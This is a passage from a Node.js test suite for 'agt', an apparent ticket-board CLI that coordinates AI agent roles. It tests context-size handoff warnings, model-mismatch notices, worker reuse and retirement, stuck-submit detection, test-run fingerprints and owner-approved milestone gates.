  assert.match(o, new RegExp(`DOD ${id} resume wcoldsmall \\(ctx 30k, idle 7\\dm, cache cold: the resume writes its context again\\)`));
  fs.writeFileSync(path.join(dir, 'agent-wopus.meta.json'), JSON.stringify({ agentType: 'agent-tickets:worker', model: 'opus' }));
  assert.doesNotMatch(r.k('context', 'wopus').out, /MODEL-MISMATCH/); // opus was asked for (an escalated worker)  // T4L9WE: coming back to its own ticket, a big cold worker is not retired for being cold, only over its maximum
  o = r.k('context', 'wcoldbig', '--same-ticket');
  assert.equal(o.code, 0);
  assert.match(o.out, /^CONTEXT wcoldbig worker 90k .* COLD\n/);
  const id2 = todo(r);
  r.k('agent', id2, 'worker', 'wcoldbig');
  r.k('question', 'new', 'apa?', '--ticket', id2, { role: 'worker', agent: 'wcoldbig' });
  r.k('answer', id2, 'Q1', 'itu');
  o = r.k('next').out;
  assert.match(o, new RegExp(`DOD ${id2} resume wcoldbig \\(ctx 90k, idle 7\\dm, cache cold: the resume writes its context again\\)`));
  assert.doesNotMatch(o, /RETIRE worker wcoldbig/);
});


test('§125: next tells the foreman to hand over past foreman_context_soft and _hard, measured from its own transcript', () => {
  const r = repo();
  const dir = path.join(CLAUDE, 'projects', '-x-fore');
  fs.mkdirSync(dir, { recursive: true });
  const turn = (n, model) => JSON.stringify({ type: 'assistant', message: { role: 'assistant', model, usage: { input_tokens: 10, cache_read_input_tokens: n, output_tokens: 1 } } });
  const f = path.join(dir, 'sess-foreman-1.jsonl');
  const id = todo(r);
  r.k('agent', id, 'worker', 'wfore'); // something in flight, so session-start has something to say
  const next = (extra = {}) => r.k('next', { env: { CLAUDE_CODE_SESSION_ID: 'sess-foreman-1', ...extra } }).out;
  fs.writeFileSync(f, turn(100000, 'claude-sonnet-5-5') + '\n');
  assert.doesNotMatch(next(), /HANDOFF|MODEL-MISMATCH/);
  fs.writeFileSync(f, turn(160000, 'claude-sonnet-5-5') + '\n');
  let o = next();
  assert.match(o, /^HANDOFF-SOON foreman context 160k tokens is over foreman_context_soft 150k \(hard 250k\): start nothing new .* hand it to the owner for a fresh session: agt handoff is not available here \(it needs AGT_HANDOFF=1 and a tmux pane\)$/m);
  assert.equal(o.split('\n')[0].startsWith('HANDOFF-SOON'), true);
  // the wording depends on the owner's opt-in (AGT_HANDOFF=1) and a tmux pane
  assert.match(next({ AGT_HANDOFF: '1', TMUX_PANE: '%1' }), /when no WAIT line is left and the analyst, if briefed, has reported, write the handoff message \(.*\) and run `agt handoff` with it \(a heredoc\), then end your turn at once: a job clears this session and the new one reads the message$/m);
  assert.match(next({ AGT_HANDOFF: '1', TMUX_PANE: '%1' }), /never name agent ids as reusable: agents of this session cannot be resumed after the clear, the new session dispatches fresh ones from the board/);
  assert.match(next(), /never name agent ids as reusable: agents of this session cannot be resumed in a fresh one, it dispatches new ones from the board\) and hand it/);
  for (const env of [{ TMUX_PANE: '%1' }, { AGT_HANDOFF: '1' }]) assert.match(next(env), /hand it to the owner for a fresh session: agt handoff is not available here/m);
  fs.writeFileSync(f, turn(260000, 'claude-opus-5-5') + '\n');
  o = next();
  assert.match(o, /^HANDOFF-NOW foreman context 260k tokens is over foreman_context_hard 250k: overdue/m);
  assert.match(o, /^MODEL-MISMATCH foreman: this session runs on claude-opus-5-5, models\.foreman says sonnet/m);
  assert.equal(r.k('context', 'foreman', { env: { CLAUDE_CODE_SESSION_ID: 'sess-foreman-1' } }).code, 3);
  // a subagent calling agt next is not measured as the foreman
  assert.doesNotMatch(r.k('next', { role: 'worker', agent: 'wfore', env: { CLAUDE_CODE_SESSION_ID: 'sess-foreman-1' } }).out, /HANDOFF/);
  // no transcript found: nothing is said
  assert.doesNotMatch(r.k('next', { env: { CLAUDE_CODE_SESSION_ID: 'nobody-here' } }).out, /HANDOFF/);
});

test('AGT-45g: over the soft limit only DoD work beside a working in_progress ticket goes out; START and work reviews are held; over hard nothing', () => {
  const r = repo({ max_parallel: 6 });
  const dir = path.join(CLAUDE, 'projects', '-x-fore');
  fs.mkdirSync(dir, { recursive: true });
  const f = path.join(dir, 'sess-home-1.jsonl');
  const at = (n) => fs.writeFileSync(f, JSON.stringify({ type: 'assistant', message: { role: 'assistant', model: 'claude-sonnet-5-5', usage: { input_tokens: 10, cache_read_input_tokens: n, output_tokens: 1 } } }) + '\n');
  const next = () => r.k('next', { env: { CLAUDE_CODE_SESSION_ID: 'sess-home-1' } }).out;
  const busy = todo(r, 'Sibuk');
  const wt = started(r, busy);
  r.k('agent', busy, 'worker', 'w1');
  const other = todo(r, 'Lain');
  const near = todo(r, 'Dekat');
  r.k('set', near, `related=${busy}`);
  const rdy = todo(r, 'Siap');
  ready(r, rdy, { worker: { role: 'worker', agent: 'w3' } });

  at(100000);
  let o = next();
  for (const line of [`DOD ${other} `, `DOD ${near} `, `START ${rdy}`]) assert.match(o, new RegExp(`^${line}`, 'm'));
  at(160000);
  o = next();
  assert.match(o, new RegExp(`^DOD ${other} `, 'm'));
  assert.match(o, new RegExp(`^WAIT ${busy} worker w1`, 'm'));
  assert.doesNotMatch(o, new RegExp(`^(DOD ${near}|START)`, 'm'));
  at(260000);
  assert.doesNotMatch(next(), /^(DOD|START|REVIEW|WORK) /m);

  // a DoD begun beside it: its review goes out, also after the work is in
  r.k('agent', other, 'worker', 'w2');
  const p = r.k('propose', other, '--done-when', '- [ ] app.txt punya baris baru', '--out-of-scope', 'Tidak mengubah check.js', { role: 'worker', agent: 'w2' });
  assert.equal(p.code, 0, p.out);
  at(160000);
  assert.match(next(), new RegExp(`^REVIEW ${other} dod `, 'm'));

  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\n');
  r.k('write', busy, 'Handoff', 'Baris empat ditambah.', W);
  assert.match(r.k('submit', busy, '--tests', 'node --test t.test.mjs', W).out, /REVIEW/);
  o = next();
  assert.match(o, new RegExp(`^REVIEW ${other} dod `, 'm'));
  assert.doesNotMatch(o, new RegExp(`^(REVIEW ${busy}|DOD ${near}|START|IDLE)`, 'm'));
  at(100000);
  assert.match(next(), new RegExp(`^REVIEW ${busy} work round 1`, 'm'));
});

test('§125: HANDOFF lines and agt context foreman state the growth per turn and the turns left, from the foreman\'s transcript', () => {
  const r = repo();
  const dir = path.join(CLAUDE, 'projects', '-x-fore');
  fs.mkdirSync(dir, { recursive: true });
  const f = path.join(dir, 'sess-growth-1.jsonl');
  const turn = (n, id) => JSON.stringify({ type: 'assistant', message: { id, role: 'assistant', model: 'claude-sonnet-5-5', usage: { input_tokens: 10, cache_read_input_tokens: n, output_tokens: 1 } } });
  const env = { CLAUDE_CODE_SESSION_ID: 'sess-growth-1' };
  const next = () => r.k('next', { env }).out;
  const write = (sizes) => fs.writeFileSync(f, sizes.map((n, i) => turn(n, `m${i}`)).join('\n') + '\n');
  const steady = (from, step, n) => Array.from({ length: n }, (_, i) => from + i * step);
  // 30 turns of +3000 ending at 160010-ish: only the last 20 count; (250000 - 160000) / 3000 = 30 turns
  write(steady(73000, 3000, 30).map((n, i, a) => n + 160000 - a.at(-1)));
  let o = next();
  assert.match(o, /^HANDOFF-SOON foreman context 160k tokens is over foreman_context_soft 150k \(hard 250k; ~3\.0k per turn over the last 20 turns, about 30 turns to foreman_context_hard\): start nothing new/m);
  let c = r.k('context', 'foreman', { env });
  assert.match(c.out, /^GROWTH ~3\.0k per turn over the last 20 turns, about 30 turns to foreman_context_hard$/m);
  // fewer than 20 turns: all of them
  write([160000 - 4000, 160000 - 3000, 160000 - 2000, 160000 - 1000, 160000]);
  assert.match(next(), /~1\.0k per turn over the last 5 turns, about 90 turns to foreman_context_hard\)/);
  // past hard: only the rate
  write(steady(200000, 2000, 31));
  o = next();
  assert.match(o, /^HANDOFF-NOW foreman context 260k tokens is over foreman_context_hard 250k \(~2\.0k per turn over the last 20 turns\): overdue/m);
  // flat, shrinking, or fewer than 5 turns: no estimate
  for (const sizes of [steady(160000, 0, 10), steady(170000, -1000, 10), [150000, 155000, 160000, 161000]]) {
    write(sizes);
    assert.doesNotMatch(next(), /per turn|turns to/);
    assert.doesNotMatch(r.k('context', 'foreman', { env }).out, /GROWTH/);
  }
  // the same message id written again (streamed records) counts once
  const t = steady(150000, 2500, 8);
  fs.writeFileSync(f, t.flatMap((n, i) => [turn(n - 100, `m${i}`), turn(n, `m${i}`), turn(n, `m${i}`)]).join('\n') + '\n');
  assert.match(next(), /foreman context 168k tokens .*~2\.5k per turn over the last 8 turns, about 33 turns to foreman_context_hard\)/);
  // synthetic and usage-less records are skipped
  fs.appendFileSync(f, JSON.stringify({ type: 'assistant', message: { id: 'syn', model: '<synthetic>', usage: { input_tokens: 0 } } }) + '\n' + JSON.stringify({ type: 'assistant', message: { id: 'nou', model: 'claude-sonnet-5-5' } }) + '\n');
  assert.match(next(), /~2\.5k per turn over the last 8 turns/);
});

test('§125: session-start measures the foreman from the hook\'s session_id / transcript_path and is silent about it when no transcript is found', () => {
  const r = repo();
  const dir = path.join(CLAUDE, 'projects', '-x-fore2');
  fs.mkdirSync(dir, { recursive: true });
  const f = path.join(dir, 'sess-hook-1.jsonl');
  fs.writeFileSync(f, JSON.stringify({ type: 'assistant', message: { role: 'assistant', model: 'claude-sonnet-5-5', usage: { input_tokens: 10, cache_read_input_tokens: 170000, output_tokens: 1 } } }) + '\n');
  r.k('agent', todo(r), 'worker', 'wfore2'); // work in flight, so the hook speaks
  const ss = (inp) => {
    const o = sh(r.dir, AGT, ['session-start'], { input: JSON.stringify({ cwd: r.dir, hook_event_name: 'SessionStart', ...inp }) });
    assert.equal(o.code, 0, o.out);
    return o.out.trim() ? JSON.parse(o.out).hookSpecificOutput.additionalContext : '';
  };
  assert.match(ss({ session_id: 'sess-hook-1' }), /^HANDOFF-SOON foreman context 170k tokens is over foreman_context_soft/m);
  assert.match(ss({ transcript_path: f }), /^HANDOFF-SOON foreman context 170k tokens/m);
  const none = ss({ session_id: 'no-such-session', transcript_path: path.join(dir, 'missing.jsonl') });
  assert.match(none, /WAIT /); // the hook still speaks about the work in flight
  assert.doesNotMatch(none, /HANDOFF|MODEL-MISMATCH/);
});

// ----- §125 review fixes -----

const subDir = (name) => {
  const dir = path.join(CLAUDE, 'projects', `-x-${name}`, 'sess1', 'subagents');
  fs.mkdirSync(dir, { recursive: true });
  return dir;
};
const aturn = (n, model) => JSON.stringify({ type: 'assistant', message: { role: 'assistant', model, usage: { input_tokens: n, output_tokens: 1 } } });
const aged = (f, minutes) => fs.utimesSync(f, new Date(Date.now() - minutes * 60000), new Date(Date.now() - minutes * 60000));

test('§125: an agent launched with no model named (meta modelNotNamed) is compared with models.<role>; a named model is still exempt', () => {
  const r = repo();
  const dir = subDir('inherit');
  fs.writeFileSync(path.join(dir, 'agent-winh.jsonl'), aturn(20000, 'claude-opus-5-5') + '\n');
  const meta = (m) => fs.writeFileSync(path.join(dir, 'agent-winh.meta.json'), JSON.stringify({ agentType: 'agent-tickets:worker', ...m }));
  meta({ model: 'claude-opus-5-5', modelNotNamed: true });
  assert.match(r.k('context', 'winh').out, /MODEL-MISMATCH \(sonnet was meant\)/);
  meta({ model: 'claude-opus-5-5' });
  assert.doesNotMatch(r.k('context', 'winh').out, /MODEL-MISMATCH/);
  meta({ model: 'claude-opus-5-5', modelNotNamed: false });
  assert.doesNotMatch(r.k('context', 'winh').out, /MODEL-MISMATCH/);
});

test('§125: next says MODEL-MISMATCH only for an agent a line names, once; retired historical workers say nothing', () => {
  const r = repo({ context_window: 1000, worker_context_max: 600, max_parallel: 20 });
  const dir = subDir('mm');
  const tw = (agent, n) => fs.writeFileSync(path.join(dir, `agent-${agent}.jsonl`), aturn(n, 'claude-opus-5-5') + '\n'); // opus, models.worker is sonnet
  idleOn(r, todo(r, 'Satu'), 'wmmold1');
  idleOn(r, todo(r, 'Dua'), 'wmmold2');
  tw('wmmold1', 700); // over the limit: retired, never named
  tw('wmmold2', 700);
  let o = r.k('next').out;
  assert.doesNotMatch(o, /MODEL-MISMATCH/);
  idleOn(r, todo(r, 'Tiga'), 'wmmnamed');
  tw('wmmnamed', 100);
  todo(r, 'Empat');
  o = r.k('next').out;
  assert.match(o, /^DOD \S+ new model=sonnet \| idle: wmmnamed /m);
  assert.equal(o.match(/^MODEL-MISMATCH .*/gm).length, 1, o);
  assert.match(o, /^MODEL-MISMATCH worker wmmnamed: it ran on claude-opus-5-5, sonnet was meant/m);
});

test('§125: after /compact the foreman is unmeasured until a new assistant turn; growth counts only the turns after the last marker', () => {
  const r = repo();
  const dir = path.join(CLAUDE, 'projects', '-x-compact');
  fs.mkdirSync(dir, { recursive: true });
  const f = path.join(dir, 'sess-compact-1.jsonl');
  const env = { CLAUDE_CODE_SESSION_ID: 'sess-compact-1' };
  r.k('agent', todo(r), 'worker', 'wcomp'); // work in flight, so there is something to say
  const turn = (n, id) => JSON.stringify({ type: 'assistant', message: { id, role: 'assistant', model: 'claude-sonnet-5-5', usage: { input_tokens: 10, cache_read_input_tokens: n, output_tokens: 1 } } });
  const boundary = JSON.stringify({ type: 'system', subtype: 'compact_boundary', content: 'Conversation compacted' });
  const summary = JSON.stringify({ type: 'user', isCompactSummary: true, message: { role: 'user', content: 'summary' } });
  const next = () => r.k('next', { env }).out;
  const huge = Array.from({ length: 8 }, (_, i) => turn(170000 + i * 1000, `a${i}`));
  fs.writeFileSync(f, huge.join('\n') + '\n');
  assert.match(next(), /^HANDOFF-SOON foreman context 177k/m);
  // either marker form, after the last usage record: nothing is said
  for (const marks of [[boundary], [summary], [boundary, summary]]) {
    fs.writeFileSync(f, [...huge, ...marks].join('\n') + '\n');
    assert.doesNotMatch(next(), /HANDOFF|MODEL-MISMATCH/);
    assert.equal(r.k('context', 'foreman', { env }).code, 2);
  }
  // a new assistant turn after the marker is measured again; growth ignores the turns before it
  const after = Array.from({ length: 5 }, (_, i) => turn(148000 + i * 3000, `b${i}`)); // 148k..160k
  fs.writeFileSync(f, [...huge, boundary, summary, ...after].join('\n') + '\n');
  const o = next();
  assert.match(o, /^HANDOFF-SOON foreman context 160k tokens .*~3\.0k per turn over the last 5 turns/m);
  // fewer than 5 turns since the marker: no estimate, though the turns before it would give one
  fs.writeFileSync(f, [...huge, boundary, ...after.slice(0, 3)].join('\n') + '\n');
  assert.doesNotMatch(next(), /per turn/);
});

test('§125: models.* accepts only the Agent tool aliases sonnet, opus, haiku, fable', () => {
  for (const m of ['sonnet', 'opus', 'haiku', 'fable']) assert.equal(repo({ models: { worker: m } }).k('next').code, 0, m);
  for (const m of ['claude-opus-5-5', 'Opus', 'gpt', '']) {
    const o = repo({ models: { reviewer: m } }).k('next');
    assert.notEqual(o.code, 0, m);
    assert.match(o.out, /models\.reviewer must be one of sonnet, opus, haiku, fable/);
  }
});

test('§125: an agent at work is not cold or retired for its idle time; over the token maximum it still retires after the job', () => {
  const r = repo();
  const dir = subDir('atwork');
  const id = todo(r);
  r.k('agent', id, 'worker', 'wwork'); // at work on the DoD
  const f = path.join(dir, 'agent-wwork.jsonl');
  fs.writeFileSync(f, aturn(90000, 'claude-sonnet-5-5') + '\n');
  aged(f, 70);
  let o = r.k('next').out;
  assert.match(o, new RegExp(`^WAIT ${id} worker wwork \\(ctx 90k, idle 7\\dm\\)$`, 'm'));
  assert.doesNotMatch(o, /cache cold|retires/);
  fs.writeFileSync(f, aturn(155000, 'claude-sonnet-5-5') + '\n');
  aged(f, 70);
  assert.match(r.k('next').out, new RegExp(`^WAIT ${id} worker wwork \\(ctx 155k, idle 7\\dm; retires at the next check\\)$`, 'm'));
  // agt workers judges the busy worker the same way: over the maximum it retires, never for being cold alone
  assert.match(r.k('workers').out, /^WORKER wwork busy on /m);
  // the same 90k worker, idle (its DoD handed over), is cold and large: retired
  const id2 = todo(r, 'Lain');
  idleOn(r, id2, 'widle');
  const g = path.join(dir, 'agent-widle.jsonl');
  fs.writeFileSync(g, aturn(90000, 'claude-sonnet-5-5') + '\n');
  aged(g, 70);
  assert.match(r.k('workers').out, /^WORKER widle retired /m);
});

test('§125: an idle worker listed on a DOD line carries a cold marker when its prompt cache is gone', () => {
  const r = repo({ max_parallel: 20 });
  const dir = subDir('coldlist');
  idleOn(r, todo(r, 'Satu'), 'wlistcold');
  idleOn(r, todo(r, 'Dua'), 'wlistwarm');
  const f = path.join(dir, 'agent-wlistcold.jsonl');
  fs.writeFileSync(f, aturn(30000, 'claude-sonnet-5-5') + '\n');
  aged(f, 70);
  fs.writeFileSync(path.join(dir, 'agent-wlistwarm.jsonl'), aturn(31000, 'claude-sonnet-5-5') + '\n');
  todo(r, 'Tiga');
  const line = r.k('next').out.split('\n').find((l) => l.startsWith('DOD '));
  assert.match(line, /wlistcold \[[^\]]*\] 30k cold/);
  assert.match(line, /wlistwarm \[[^\]]*\] 31k(,|$)/);
});

// ----- worker reuse (AGT-40..43, §119) -----

// A worker that wrote a DoD and handed it over is idle (its ticket waits
// for a reviewer); a worker recorded on a ticket in its DoD stage is busy.
const idleOn = (r, id, agent) => {
  r.k('agent', id, 'worker', agent);
  assert.equal(r.k('propose', id, '--done-when', '- [ ] x ada', '--out-of-scope', 'y', { role: 'worker', agent }).code, 0);
};
const fakeTranscript = (agent, tokens) => {
  const dir = path.join(CLAUDE, 'projects', '-x-proj', 'sess-reuse', 'subagents');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, `agent-${agent}.jsonl`), JSON.stringify({ type: 'assistant', message: { usage: { input_tokens: tokens, output_tokens: 1 } } }) + '\n');
};

test('§119: next reuses an idle related worker, never the same one twice in a pass, else lists idle workers', () => {
  const r = repo({ context_window: 1000, worker_context_max: 600, max_parallel: 20 });
  const a = todo(r, 'FRM-03 Formulir alamat');
  const b = todo(r, 'FRM-04 Formulir telepon');
  idleOn(r, a, 'qFrmIdle');
  r.k('agent', b, 'worker', 'qFrmBusy'); // newest, but at work
  fakeTranscript('qFrmIdle', 120);
  const t1 = todo(r, 'FRM-05 Formulir kota', ['--related', `${a},${b}`]);
  const t2 = todo(r, 'FRM-06 Formulir pos', ['--related', a]);
  let o = r.k('next').out;
  assert.match(o, new RegExp(`^DOD ${t1} reuse qFrmIdle from ${a} \\(ctx 120, idle \\d+m\\)$`, 'm'));
  assert.match(o, new RegExp(`^DOD ${t2} new model=sonnet \\(related worker qFrmIdle goes to ${t1} now; or wait for it, AGT-43\\)$`, 'm'));
  // no related worker free: new, with at most two idle workers (newest first)
  const c = todo(r, 'SLD-04 Slider harga');
  const d = todo(r, 'Halaman profil pengguna dengan foto dan riwayat pesanan lengkap');
  const e = todo(r, 'Laporan bulanan');
  idleOn(r, c, 'qSld');
  idleOn(r, d, 'qLong');
  idleOn(r, e, 'qOver');
  fakeTranscript('qSld', 200);
  fakeTranscript('qOver', 700); // over the limit: never listed
  r.k('agent', t1, 'worker', 'qFrmIdle'); // now at work on t1
  const n = todo(r, 'Ekspor CSV');
  o = r.k('next').out;
  const line = o.split('\n').find((l) => l.startsWith(`DOD ${n} `));
  assert.equal(line, `DOD ${n} new model=sonnet | idle: qLong [${d} Halaman profil pengguna dengan foto dan…] ?, qSld [${c} SLD] 200`);
  assert.ok(line.length <= 200);
  assert.doesNotMatch(o, /qOver/);
  // agt workers: one line per worker, for every role
  o = r.k('workers', { role: 'analyst' });
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, new RegExp(`^WORKER qFrmIdle busy on ${t1} ctx 120 tickets: ${t1} FRM, ${a} FRM$`, 'm'));
  assert.match(o.out, new RegExp(`^WORKER qOver retired ctx 700(, idle \\d+m)? tickets: ${e} Laporan bulanan$`, 'm'));
  assert.match(o.out, new RegExp(`^WORKER qSld idle ctx 200(, idle \\d+m)? tickets: ${c} SLD$`, 'm'));
  assert.match(o.out, new RegExp(`^WORKER qFrmBusy busy on ${b} ctx \\? tickets: ${b} FRM$`, 'm'));
  assert.equal(o.out.trim().split('\n').length, 5);
});

test('§119/AGT-43: a ticket back to a worker busy elsewhere, or already named in the pass, is no plain resume', () => {
  const r = repo({ max_parallel: 20 });
  const a = todo(r, 'Satu');
  const b = todo(r, 'Dua');
  submitted(r, a);
  submitted(r, b);
  for (const id of [a, b]) assert.match(r.k('verdict', id, 'reject', '--note', 'baris tidak ada', '--grounds', 'done-when:1', R).out, /REJECTED/);
  // both rejected to w1, which is idle: the first resumes it, the second waits for it
  let o = r.k('next').out;
  const [first, second] = [a, b].sort();
  assert.match(o, new RegExp(`^WORK ${first} resume w1 rejected`, 'm'));
  assert.match(o, new RegExp(`^WORK ${second} resume w1 \\(goes to ${first} now; wait for it, or new — AGT-43\\) rejected`, 'm'));
  // w1 is then at work on a third ticket: neither comes back to it plainly
  const c3 = todo(r, 'Tiga');
  r.k('agent', c3, 'worker', 'w1');
  o = r.k('next').out;
  for (const id of [a, b]) assert.match(o, new RegExp(`^WORK ${id} resume w1 \\(busy on ${c3}; wait for it, or new — AGT-43\\) rejected`, 'm'));
  assert.doesNotMatch(o, /^WORK \S+ resume w1 rejected/m);
});

test('§119: the worker brief names the related tickets whose Handoff to read', () => {
  const r = repo();
  const a = todo(r, 'Bagian satu');
  submitted(r, a);
  const n = todo(r, 'Bagian dua', ['--related', a]);
  r.k('agent', n, 'worker', 'w2');
  let o = r.k('brief', n, '--role', 'worker', { role: 'worker', agent: 'w2' });
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, new RegExp(`^READ THE HANDOFF OF ${a} before you start`, 'm'));
  assert.match(o.out, /Resumed for another ticket: your earlier ticket and its worktree are/);
  const plain = todo(r, 'Bagian tiga');
  r.k('agent', plain, 'worker', 'w3');
  assert.doesNotMatch(r.k('brief', plain, '--role', 'worker', { role: 'worker', agent: 'w3' }).out, /READ THE HANDOFF/);
});

// ----- lessons (REC-5..8) -----

test('lessons: workers add, the limit is checked, next asks the analyst to tidy', () => {
  const r = repo({ lessons_limit: 1 });
  assert.match(r.k('lessons', 'add', 'Tes yang membuka server harus menutupnya.', W).out, /ADDED lesson 1/);
  assert.equal(r.k('lessons', 'add', 'x', R).code, 6);
  assert.match(r.k('lessons', 'add', 'Jangan menebak port.', W).out, /LESSONS-FULL 2\/1/);
  assert.equal(r.k('lessons', 'check').code, 1);
  assert.match(r.k('lessons').out, /^1\. Tes yang membuka server harus menutupnya\.$/m);
  assert.match(r.k('next').out, /LESSONS-FULL 2\/1: ask the analyst to tidy/);
});

// ----- fixes: AGT-44, board in git, TEST-6, REC-3, MIL-14, guard, LIFE-T22, DOD-30 -----

test('AGT-44: repeated failed submits of the same worker show STUCK; a new worker clears it', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  commit(wt, 'app.txt', 'BROKEN\n');
  r.k('write', id, 'Handoff', 'x', W);
  r.k('agent', id, 'worker', 'w1');
  assert.equal(r.k('submit', id, '--tests', 'node --test t.test.mjs', W).code, 1);
  assert.match(r.k('next').out, new RegExp(`WAIT ${id} worker w1`));
  assert.equal(r.k('submit', id, W).code, 1);
  let o = r.k('next');
  assert.match(o.out, new RegExp(`^STUCK ${id} worker w1: 2 failed submits in a row on the same failing tests`, 'm'));
  assert.doesNotMatch(o.out, /WAIT/);
  r.k('agent', id, 'worker', 'w7');
  o = r.k('next');
  assert.doesNotMatch(o.out, /STUCK/);
  assert.match(o.out, new RegExp(`WAIT ${id} worker w7`));
});

test('board in git: init commits the board on main; commands leave it for agt commit-board', () => {
  const r = repo();
  assert.match(r.git('log', '--format=%s', '-1', '--', '.agent-tickets/settings.json').out, /agt init/);
  assert.equal(r.git('ls-files', '.agent-tickets/todo/.gitkeep', '.agent-tickets/lessons.md').out.trim().split('\n').length, 2);
  const id = idOf(r.k('new', 'X', '--todo', '--milestone', 'next', '--request', 'Y ada.', { role: 'analyst' }).out);
  r.k('agent', id, 'worker', 'w1');
  r.k('set', id, 'related=');
  assert.match(r.git('status', '--porcelain', '--', '.agent-tickets').out, /todo|log/); // no commit after a command
  assert.match(r.k('commit-board').out, /COMMITTED/);
  assert.equal(r.git('status', '--porcelain').out.trim(), '');
  assert.match(r.git('show', '--stat', '--format=', 'HEAD').out, new RegExp(`log/${id}\\.jsonl`));
  const wt = started(r, id);
  assert.ok(!fs.existsSync(path.join(wt, '.agent-tickets')));
  assert.equal(r.git('check-ignore', '-q', path.join(r.dir, '.agent-tickets', 'worktrees', 'x')).code, 0);
});

test('TEST-6, REC-3: --failed narrows only the caller\'s own last failed run; every run carries the content fingerprint', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  commit(wt, 'app.txt', 'one\nfour\n');
  r.k('write', id, 'Handoff', 'x', W);
  r.k('agent', id, 'reviewer', 'r1');
  assert.match(r.k('test', id, '--failed', W).out, /no failed run of yours \(worker:w1\)/);
  assert.equal(r.k('submit', id, '--tests', 'node --test t.test.mjs', W).code, 0);
  // the reviewer's sabotage run in a copy fails on purpose
  const d = tmpdir('agt-copy-');
  sh(wt, 'sh', ['-c', `git archive HEAD | tar -x -C ${d}`]);
  fs.writeFileSync(path.join(d, 'app.txt'), 'BROKEN\n');
  assert.equal(r.k('test', id, '--dir', d, '--', 'node', '--test', 't.test.mjs', R).code, 1);
  assert.match(r.k('test', id, '--failed', W).out, /no failed run of yours/);
  assert.match(r.k('test', id, '--failed', R).out, /rerun-own/);
  const runs = fs.readFileSync(path.join(r.dir, '.agent-tickets', 'log', `${id}.jsonl`), 'utf8').trim().split('\n').map(JSON.parse).filter((e) => e.event === 'test');
  assert.ok(runs.every((e) => /^[0-9a-f]{40}$/.test(e.fingerprint)), JSON.stringify(runs.map((e) => e.fingerprint)));
  const submit = runs.find((e) => e.kind === 'submit');
  const sabotage = runs.find((e) => e.by === 'reviewer:r1' && e.kind === 'test');
  assert.notEqual(sabotage.fingerprint, submit.fingerprint);
  // the same content, in the worktree or in a clean copy, has the submit's fingerprint
  r.k('test', id, '--fast', W);
  const d2 = tmpdir('agt-copy-');
  sh(wt, 'sh', ['-c', `git archive HEAD | tar -x -C ${d2}`]);
  r.k('test', id, '--dir', d2, '--', 'node', 'check.js', R);
  const later = fs.readFileSync(path.join(r.dir, '.agent-tickets', 'log', `${id}.jsonl`), 'utf8').trim().split('\n').map(JSON.parse).filter((e) => e.event === 'test').slice(-2);
  for (const e of later) assert.equal(e.fingerprint, submit.fingerprint);
});

test('MIL-14: the gate waits for unpaid Shortcut debts (or the owner accepting them) and for Manual checks reviewed', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  const ms = fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  commit(wt, 'slow.js', c(`TechDebt Shortcut ${ms}: query belum diindeks.`) + '\n' + c(`TechDebt Shortcut ${ms}: cache belum ada.`) + '\nmodule.exports = 1;\n');
  r.k('write', id, 'Handoff', 'x', W);
  r.k('write', id, 'Manual checks', '- [ ] tampilan di ponsel', W);
  r.k('submit', id, '--tests', 'none', W);
  r.k('verdict', id, 'pass', '--note', 'ok', R);
  assert.match(r.k('land').out, /LANDED[\s\S]*FULLTESTS PASS/);
  let o = r.k('milestone', 'show', ms);
  assert.match(o.out, /DEBT-DUE slow\.js:1/);
  assert.match(o.out, new RegExp(`MANUAL-CHECKS ${id} NOT REVIEWED`));
  o = r.k('milestone', 'pass', ms, '--words', 'lolos');
  assert.equal(o.code, 1);
  assert.match(o.out, /2 debt\(s\) due at this milestone are not paid \(MIL-14 b\)[\s\S]*slow\.js:1[\s\S]*slow\.js:2/);
  assert.match(o.out, /--accept-debts slow\.js:1,slow\.js:2/);
  // each debt is named; a debt left out, or a name that hits nothing, is refused
  o = r.k('milestone', 'pass', ms, '--words', 'lolos', '--accept-debts', 'slow.js:1');
  assert.equal(o.code, 1);
  assert.match(o.out, /does not name every debt[\s\S]*not named:\n {2}slow\.js:2 /);
  o = r.k('milestone', 'pass', ms, '--words', 'lolos', '--accept-debts', 'slow.js:1,slow.js:2,other.js:9');
  assert.equal(o.code, 1);
  assert.match(o.out, /names "other\.js:9", which is no debt due/);
  o = r.k('milestone', 'pass', ms, '--words', 'lolos, utang query diterima', '--accept-debts', 'slow.js:1,slow.js:2');
  assert.match(o.out, /Manual checks not reviewed by the owner yet \(MIL-14 c\)/);
  assert.equal(r.k('milestone', 'checked', ms, '--words', 'sudah saya cek', { role: 'analyst' }).code, 6);
  assert.match(r.k('milestone', 'checked', ms, '--words', 'sudah saya cek di ponsel').out, new RegExp(`REVIEWED ${id} Manual checks`));
  assert.match(r.k('milestone', 'show', ms).out, new RegExp(`MANUAL-CHECKS ${id} reviewed`));
  o = r.k('milestone', 'pass', ms, '--words', 'lolos, utang query diterima', '--accept-debts', 'slow.js:1 slow.js:2');
  assert.match(o.out, /GATE-PASSED[\s\S]*ACCEPTED-FOR-GOOD slow\.js:1[\s\S]*ACCEPTED-FOR-GOOD slow\.js:2/);
});

test('23JXDZ: a milestone reached and not passed is one TO REVIEW item with its gate conditions, under its MS id; it leaves once the gate passes', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  const ms = fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  commit(wt, 'slow.js', c(`TechDebt Shortcut ${ms}: query belum diindeks.`) + '\nmodule.exports = 1;\n');
  r.k('write', id, 'Handoff', 'x', W);
  r.k('write', id, 'Manual checks', '- [ ] tampilan di ponsel', W);
  r.k('submit', id, '--tests', 'none', W);
  r.k('verdict', id, 'pass', '--note', 'ok', R);
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.match(r.k('land').out, /LANDED[\s\S]*FULLTESTS PASS/);
  const want = `${ms}: all tickets done; the gate waits for you. Full tests: green · Debts due: 1 unpaid · Manual checks: 1 not reviewed.`;
  let out = r.k('questions').out;
  assert.match(out, /^TO REVIEW 1: /m);
